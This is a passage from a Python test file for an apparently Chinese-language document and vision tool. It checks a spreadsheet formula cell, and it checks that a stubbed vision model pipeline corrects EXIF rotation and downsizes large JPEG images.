    wb = load_workbook(io.BytesIO(xlsx_res["content"]))
    assert wb["1 部门预算"]["B4"].value == "=SUM(B2:B3)"


def test_u11_vision_exif_transpose_and_large_image_resize(monkeypatch):
    monkeypatch.setattr(settings, "llm_api_key", "key")
    monkeypatch.setattr(settings, "llm_base_url", "https://model.example/v1")
    monkeypatch.setattr(settings, "llm_model", "vl-model")
    captured = {}

    def fake_multi(system, prompt, images, **kwargs):
        captured["images"] = images
        return "【图像类型与概览】已正确旋转并缩放。"

    monkeypatch.setattr(llm, "vision_multi", fake_multi)
    # 构造带 EXIF 90 度旋转标记的大图 (2600 x 1200)
    im = Image.new("RGB", (2600, 1200), "white")
    exif = Image.Exif()
    exif[274] = 6  # 旋转 90 度后应为高 > 宽
    buf = io.BytesIO()
    im.save(buf, "JPEG", exif=exif)

    out = vision.analyze_chat_images([("竖拍合同.jpg", buf.getvalue())], "读取合同抬头")
    assert out["ok"]
    meta = out["images"][0]
    assert meta["height"] > meta["width"]  # EXIF 旋转生效
    assert max(meta["width"], meta["height"]) <= vision.MAX_IMAGE_EDGE  # 自动缩放至 2048 以内
